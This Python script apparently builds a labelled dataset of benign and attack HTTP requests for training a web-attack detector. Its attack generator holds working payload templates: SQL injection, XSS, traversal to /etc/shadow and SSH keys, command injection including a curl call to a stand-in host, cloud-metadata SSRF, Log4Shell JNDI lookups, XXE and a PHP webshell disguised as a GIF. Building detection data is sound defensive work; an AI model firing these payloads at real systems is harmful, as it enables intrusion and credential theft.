#!/usr/bin/env python3
"""Broad benign traffic plus grammar-augmented attacks.

Attacks and benign requests share one endpoint and method pool, so the
n-gram model cannot learn "GET /api/account is an attack".  Benign payloads
cover date filters, pagination, Korean text, uploads, auth tokens, webhooks
and OAuth redirects; attacks are generated from grammars with random
identifiers, hosts and encodings.

Usage:
  python3 scripts/broad_corpus.py --out /tmp/corpus_broad.json
"""

from __future__ import annotations

import argparse
import hashlib
import json
import random
import urllib.parse
from pathlib import Path

UAS = [
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1",
]

ENDPOINTS = [
    "/api/orders", "/api/account", "/api/catalog/search", "/api/reviews", "/api/auth/login",
    "/api/auth/signup", "/api/reports/query", "/api/settings", "/api/files", "/api/media/upload",
    "/api/messages", "/api/notifications", "/api/invoices", "/api/payments", "/api/subscriptions",
    "/api/coupons", "/api/cart/quote", "/api/addresses", "/api/shipments", "/api/refunds",
    "/api/tickets", "/api/comments", "/api/projects", "/api/tasks", "/api/search",
    "/api/users", "/api/teams", "/api/roles", "/api/audit", "/api/metrics", "/api/health",
    "/api/exports", "/api/imports", "/api/webhooks", "/api/integrations", "/api/tokens",
    "/api/sessions", "/api/preferences", "/api/dashboard", "/api/widgets", "/api/analytics",
    "/api/events", "/api/logs", "/api/jobs", "/api/queues", "/api/cache", "/api/storage",
    "/api/assets", "/api/documents", "/api/signatures", "/api/contracts", "/api/vendors",
    "/api/inventory", "/api/warehouses", "/api/pricing", "/api/taxes", "/api/languages",
    "/api/regions", "/api/feature-flags", "/api/profile", "/api/sso/continue", "/api/console",
]

METHODS = ["GET", "GET", "POST", "POST", "PUT", "PATCH", "DELETE"]

BENIGN_TERMS = [
    "환불 규정", "배송 조회", "비밀번호 변경", "회원 등급", "쿠폰 사용법",
    "select a plan", "option disabled state", "union station map", "drop shadow guide",
    "javascript array filter", "sqlite backup", "java runtime version", "xml parser",
    "graphql schema", "jwt refresh", "redirect loop", "host header nginx",
    "backup schedule", "swagger docs", "kubernetes ingress", "docker compose",
    "error 403 troubleshooting", "http 502 gateway", "cdn cache control",
    "sitemap submission", "robots meta tag", "canonical url", "hreflang",
    "structured data json-ld", "webp image format", "lazy loading", "core web vitals",
    "typescript generics", "rust borrow checker", "python asyncio", "react hooks",
    "spring boot actuator", "rails migrations", "django queryset", "laravel queue",
]

CITIES = ["서울", "부산", "대전", "광주", "인천", "수원", "제주"]
STREETS = ["테헤란로", "강남대로", "세종대로", "중앙로", "한강로"]
NAMES = ["김민수", "이서연", "박준호", "최지우", "정하늘", "한지민", "오세훈"]
ITEMS = ["무선 키보드", "모니터 받침대", "USB-C 허브", "노트북 파우치", "웹캠", "마우스 패드"]


def split_for(identifier: str) -> str:
    bucket = int(hashlib.sha256(identifier.encode()).hexdigest()[:8], 16) % 100
    return "train" if bucket < 70 else "heldout"


def item(identifier: str, category: str, label: str, split: str, method: str, path: str, *,
         query=None, body=None, ctype=None, headers=None) -> dict:
    base = {
        "User-Agent": UAS[len(identifier) % len(UAS)],
        "Accept": "application/json, text/plain, */*",
        "Accept-Language": "ko-KR,ko;q=0.9,en-US;q=0.8",
        "Origin": "https://app.example.com",
        "Referer": "https://app.example.com/app",
        "X-Request-Id": hashlib.sha1(identifier.encode()).hexdigest()[:16],
        "Cookie": f"session=s%3A{hashlib.sha1(identifier.encode()).hexdigest()[:24]}; theme=light",
    }
    if headers:
        base.update(headers)
    return {
        "id": identifier, "source": "broad", "category": category, "label": label,
        "split": split, "method": method, "path": path, "query": query,
        "headers": base, "body": body, "content_type": ctype,
    }


def benign_items(count: int, rng: random.Random) -> list[dict]:
    rows: list[dict] = []
    for index in range(count):
        ident = f"broad-normal-{index:05d}"
        split = split_for(ident)
        method = METHODS[index % len(METHODS)]
        path = ENDPOINTS[rng.randrange(len(ENDPOINTS))]
        term = BENIGN_TERMS[rng.randrange(len(BENIGN_TERMS))]
        name = NAMES[rng.randrange(len(NAMES))]
        kind = index % 20
        if kind == 0:
            rows.append(item(ident, "normal_query", "normal", split, "GET", path,
                             query=urllib.parse.urlencode({"page": index % 9 + 1, "size": rng.choice([10, 20, 50]),
                                                           "sort": rng.choice(["created_at desc", "name asc", "updated_at desc"])})))
        elif kind == 1:
            rows.append(item(ident, "normal_search", "normal", split, "GET", path,
                             query=urllib.parse.urlencode({"q": term, "lang": "ko", "page": index % 5 + 1})))
        elif kind == 2:
            rows.append(item(ident, "normal_create", "normal", split, "POST", path,
                             body=json.dumps({"name": f"{ITEMS[index % len(ITEMS)]} {index}",
                                              "description": f"{name}님이 등록한 항목입니다. {term}",
                                              "price": 1000 + index, "currency": "KRW",
                                              "tags": ["신규", "배송"], "active": True}, ensure_ascii=False),
                             ctype="application/json"))
        elif kind == 3:
            rows.append(item(ident, "normal_update", "normal", split, "PUT", path,
                             body=json.dumps({"id": f"obj-{index:06d}", "status": rng.choice(["active", "paused", "archived"]),
                                              "settings": {"notify": True, "frequency": "weekly"},
                                              "shipping": {"city": CITIES[index % len(CITIES)],
                                                           "street": STREETS[index % len(STREETS)],
                                                           "zip": f"{10000 + index % 9000}"}}, ensure_ascii=False),
                             ctype="application/json"))
        elif kind == 4:
            rows.append(item(ident, "normal_patch", "normal", split, "PATCH", path,
                             body=json.dumps({"nickname": name, "bio": "안녕하세요! 잘 부탁드립니다.",
                                              "avatar": f"https://cdn.example.com/a/{index}.png"}, ensure_ascii=False),
                             ctype="application/json"))
        elif kind == 5:
            rows.append(item(ident, "normal_delete", "normal", split, "DELETE",
                             f"{path}/{rng.randrange(100000, 999999)}"))
        elif kind == 6:
            boundary = f"----BroadBoundary{index:012x}"
            payload = b"\x89PNG\r\n\x1a\n" + bytes(range(0, 64))
            body = (
                f"--{boundary}\r\n"
                f'Content-Disposition: form-data; name="image"; filename="photo{index}.png"\r\n'
                "Content-Type: image/png\r\n\r\n"
            ).encode() + payload + f"\r\n--{boundary}--\r\n".encode()
            row = item(ident, "normal_upload", "normal", split, "POST", path,
                       ctype=f"multipart/form-data; boundary={boundary}")
            row["body"] = body.decode("latin-1")
            rows.append(row)
        elif kind == 7:
            rows.append(item(ident, "normal_import", "normal", split, "POST", path,
                             body="name,email,phone\n" + "\n".join(
                                 f"{NAMES[i % len(NAMES)]},user{i}@example.com,010-1234-{1000 + i}" for i in range(5)),
                             ctype="text/csv"))
        elif kind == 8:
            token = ("eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9."
                     + "eyJzdWIiOiIxMjM0IiwiZXhwIjo5OTk5OTk5OTk5fQ."
                     + "a" * 43)
            rows.append(item(ident, "normal_auth", "normal", split, "GET", path,
                             headers={"Authorization": f"Bearer {token}"}))
        elif kind == 9:
            rows.append(item(ident, "normal_redirect", "normal", split, "GET", path,
                             query=urllib.parse.urlencode({"next": "/account/orders", "state": f"st{index}"})))
        elif kind == 10:
            rows.append(item(ident, "normal_template", "normal", split, "POST", path,
                             body=json.dumps({"template": "order-shipped", "to": f"user{index}@example.com",
                                              "vars": {"name": name, "orderNo": f"ORD-{index}"}}, ensure_ascii=False),
                             ctype="application/json"))
        elif kind == 11:
            rows.append(item(ident, "normal_webhook", "normal", split, "POST", path,
                             body=json.dumps({"url": f"https://hooks.example.com/events/{index}",
                                              "events": ["order.paid", "order.shipped"],
                                              "active": True}), ctype="application/json"))
        elif kind == 12:
            rows.append(item(ident, "normal_filter", "normal", split, "POST", path,
                             body=json.dumps({"from": "2026-01-01", "to": "2026-03-31",
                                              "groupBy": "month", "metrics": ["revenue", "orders"],
                                              "limit": 100, "timezone": "Asia/Seoul"}), ctype="application/json"))
        elif kind == 13:
            rows.append(item(ident, "normal_address", "normal", split, "GET", path,
                             query=urllib.parse.urlencode({"q": f"{CITIES[index % len(CITIES)]} {STREETS[index % len(STREETS)]}",
                                                           "limit": 10})))
        elif kind == 14:
            # Admin list screens send SQL-like filters; they are normal traffic.
            status = rng.choice(["paid", "pending", "shipped", "refunded"])
            rows.append(item(ident, "normal_sql_filter", "normal", split, "POST", path,
                             body=json.dumps({"filter": f"created_at >= '2026-01-01' AND status = '{status}'",
                                              "sort": "created_at desc", "limit": 50}), ctype="application/json"))
        elif kind == 15:
            low = rng.randrange(1000, 9000)
            rows.append(item(ident, "normal_sql_filter", "normal", split, "GET", path,
                             query=urllib.parse.urlencode({"filter": f"price BETWEEN {low} AND {low + 5000}",
                                                           "q": term, "page": index % 4 + 1})))
        elif kind == 16:
            rows.append(item(ident, "normal_sql_filter", "normal", split, "POST", path,
                             body=json.dumps({"where": {"status": {"$in": ["paid", "shipped"]},
                                                       "created_at": {"$gte": "2026-01-01"}},
                                              "include": ["customer", "items"],
                                              "name": {"$like": "%" + term + "%"}}, ensure_ascii=False),
                             ctype="application/json"))
        elif kind == 17:
            rows.append(item(ident, "normal_file_meta", "normal", split, "POST", path,
                             body=json.dumps({"name": f"report-{index}.pdf", "size": 10240 + index,
                                              "mime": "application/pdf", "checksum": f"{index:032x}",
                                              "uploadedBy": f"user{index % 50}@example.com"}), ctype="application/json"))
        elif kind == 18:
            rows.append(item(ident, "normal_short", "normal", split, method, path,
                             body=json.dumps({"id": f"obj-{index}", "status": "ok"}), ctype="application/json"))
        else:
            rows.append(item(ident, "normal_attachment", "normal", split, "POST", path,
                             body=json.dumps({"filename": f"invoice-{index}.pdf", "contentType": "application/pdf",
                                              "size": 4096 + index, "sha256": f"{index:032x}",
                                              "url": f"https://cdn.example.com/files/{index}.pdf"}), ctype="application/json"))
    return rows


def augmented_attacks(count: int, rng: random.Random) -> list[dict]:
    rows: list[dict] = []
    hosts = ["evil.test", "198.51.100.7", "malware.example", "203.0.113.9"]
    files = ["/etc/passwd", "/etc/shadow", "/proc/self/environ", "C:\\windows\\win.ini", "/root/.ssh/id_rsa"]
    cmds = ["id", "whoami", "uname -a", "cat /etc/hostname", "curl http://198.51.100.7/x", "sleep 4"]
    fields = ["id", "q", "filter", "name", "url", "host", "comment", "file", "value", "path", "next", "email"]
    for index in range(count):
        ident = f"broad-attack-{index:05d}"
        split = "train"
        method = METHODS[index % len(METHODS)]
        path = ENDPOINTS[rng.randrange(len(ENDPOINTS))]
        field = fields[rng.randrange(len(fields))]
        token = rng.randrange(1000, 999999)
        kind = index % 18
        if kind == 0:
            payload = rng.choice([
                f"{token}' OR {rng.randrange(1, 9)}={rng.randrange(1, 9)}--",
                f"'{rng.choice('axq')}'='{rng.choice('axq')}' OR 1=1",
                f"{token}) UNION SELECT {','.join(str(i) for i in range(1, rng.randrange(2, 6)))}--",
                f"{token}' AND (SELECT {rng.randrange(1, 9)})={rng.randrange(1, 9)}--",
                f"{token}' ORDER BY {rng.randrange(5, 30)}--",
                f"{token}\" OR \"1\"=\"1",
            ])
            rows.append(item(ident, "aug_sqli", "attack", split, method, path,
                             body=json.dumps({field: payload, "limit": 20}), ctype="application/json"))
        elif kind == 1:
            tag = rng.choice(["svg", "img", "video", "details", "body", "math"])
            attr = rng.choice(["onload", "onerror", "ontoggle", "onpageshow", "onfocus"])
            fn = rng.choice(["alert", "confirm", "prompt"])
            payload = f"<{tag} {attr}={fn}({rng.randrange(1, 9)})>"
            if rng.random() < 0.4:
                payload = f"<{tag}/>{payload}"
            rows.append(item(ident, "aug_xss", "attack", split, method, path,
                             body=json.dumps({field: f"좋아요 {payload}"}, ensure_ascii=False), ctype="application/json"))
        elif kind == 2:
            target = rng.choice(files)
            payload = "../" * rng.randrange(2, 9) + target.lstrip("/")
            rows.append(item(ident, "aug_traversal", "attack", split, method, path,
                             query=urllib.parse.urlencode({field: payload})))
        elif kind == 3:
            sep = rng.choice([";", "|", "&&", "$(", "`"])
            payload = f"host{token}.example.com{sep}{rng.choice(cmds)}" + ("`" if sep == "`" else "")
            rows.append(item(ident, "aug_cmdi", "attack", split, method, path,
                             body=json.dumps({field: payload}), ctype="application/json"))
        elif kind == 4:
            target = rng.choice(["127.0.0.1", "169.254.169.254", "10.0.0.1", "192.168.1.1",
                                 f"127.0.0.{rng.randrange(2, 9)}", "localhost"])
            rows.append(item(ident, "aug_ssrf", "attack", split, method, path,
                             body=json.dumps({"url": f"http://{target}:{rng.choice([80, 443, 6379, 8500])}/"}),
                             ctype="application/json"))
        elif kind == 5:
            expr = rng.choice(["7*7", "config", "self.__class__", "__subclasses__()", "''.join(['a'])"])
            payload = rng.choice(["{{%s}}", "${%s}", "<%%= %s %%>", "{%s}"]) % expr
            rows.append(item(ident, "aug_ssti", "attack", split, method, path,
                             body=json.dumps({field: f"안내 {payload}"}, ensure_ascii=False), ctype="application/json"))
        elif kind == 6:
            rows.append(item(ident, "aug_xxe", "attack", split, method, path,
                             body=f'<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file://{rng.choice(files)}">]><r>&x;</r>',
                             ctype="application/xml"))
        elif kind == 7:
            rows.append(item(ident, "aug_log4shell", "attack", split, method, path,
                             headers={"X-Client-Trace": f"trace-{index} ${{jndi:ldap://{rng.choice(hosts)}/x}}"}))
        elif kind == 8:
            rows.append(item(ident, "aug_nosql", "attack", split, method, path,
                             body=json.dumps({field: {"$ne": None, "$gt": ""}}), ctype="application/json"))
        elif kind == 9:
            rows.append(item(ident, "aug_ldap", "attack", split, method, path,
                             body=json.dumps({field: f"*)(uid=*))(|(uid=*{token}"}), ctype="application/json"))
        elif kind == 10:
            rows.append(item(ident, "aug_jwt", "attack", split, method, path,
                             headers={"Authorization": "Bearer eyJhbGciOiJub25lIn0.eyJyb2xlIjoiYWRtaW4ifQ.c2ln"}))
        elif kind == 11:
            boundary = f"----Aug{index:012x}"
            body = (
                f"--{boundary}\r\n"
                f'Content-Disposition: form-data; name="f"; filename="x{index}.gif"\r\n'
                "Content-Type: image/gif\r\n\r\n"
                f"GIF89a<?php system($_GET['c']); ?>\r\n--{boundary}--\r\n"
            )
            rows.append(item(ident, "aug_webshell", "attack", split, method, path,
                             body=body, ctype=f"multipart/form-data; boundary={boundary}"))
        elif kind == 12:
            rows.append(item(ident, "aug_prototype", "attack", split, method, path,
                             body=json.dumps({field: {"__proto__": {"isAdmin": True}}}), ctype="application/json"))
        elif kind == 13:
            rows.append(item(ident, "aug_crlf", "attack", split, method, path,
                             query=urllib.parse.urlencode({field: f"ko%0d%0aX-Test:%20{token}"})))
        elif kind == 14:
            rows.append(item(ident, "aug_redirect", "attack", split, method, path,
                             query=urllib.parse.urlencode({field: f"//{rng.choice(hosts)}/login"})))
        elif kind == 15:
            rows.append(item(ident, "aug_deserialization", "attack", split, method, path,
                             body=rng.choice([
                                 'O:3:"Foo":1:{s:3:"cmd";s:2:"id";}',
                                 "rO0ABXNyABdqYXZhLnV0aWwuUHJpb3JpdHlRdWV1ZQAAAAAAAAABAwAAeHB4",
                                 "gASVHwAAAAAAAACMBXBvc2l4lIwGc3lzdGVtlJOUjAJpZJSFlFKULg==",
                             ]), ctype="application/json"))
        elif kind == 16:
            rows.append(item(ident, "aug_graphql", "attack", split, method, path,
                             body=json.dumps({"query": f'query{{node(id:"{rng.choice(files)}"){{id}}}}'}),
                             ctype="application/json"))
        else:
            rows.append(item(ident, "aug_json_dup", "attack", split, method, path,
                             body=f'{{"{field}":"user","{field}":"admin","id":{token}}}', ctype="application/json"))
    return rows


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--out", required=True)
    parser.add_argument("--normals", type=int, default=8000)
    parser.add_argument("--attacks", type=int, default=6000)
    args = parser.parse_args()
    rng = random.Random(20261201)
    rows = benign_items(args.normals, rng) + augmented_attacks(args.attacks, rng)
    Path(args.out).write_text(json.dumps(rows, ensure_ascii=False, indent=1), encoding="utf-8")
    print(f"wrote {args.out}: {len(rows)} requests "
          f"({sum(1 for r in rows if r['label']=='normal')} normal, "
          f"{sum(1 for r in rows if r['label']=='attack')} augmented attacks)")


if __name__ == "__main__":
    main()
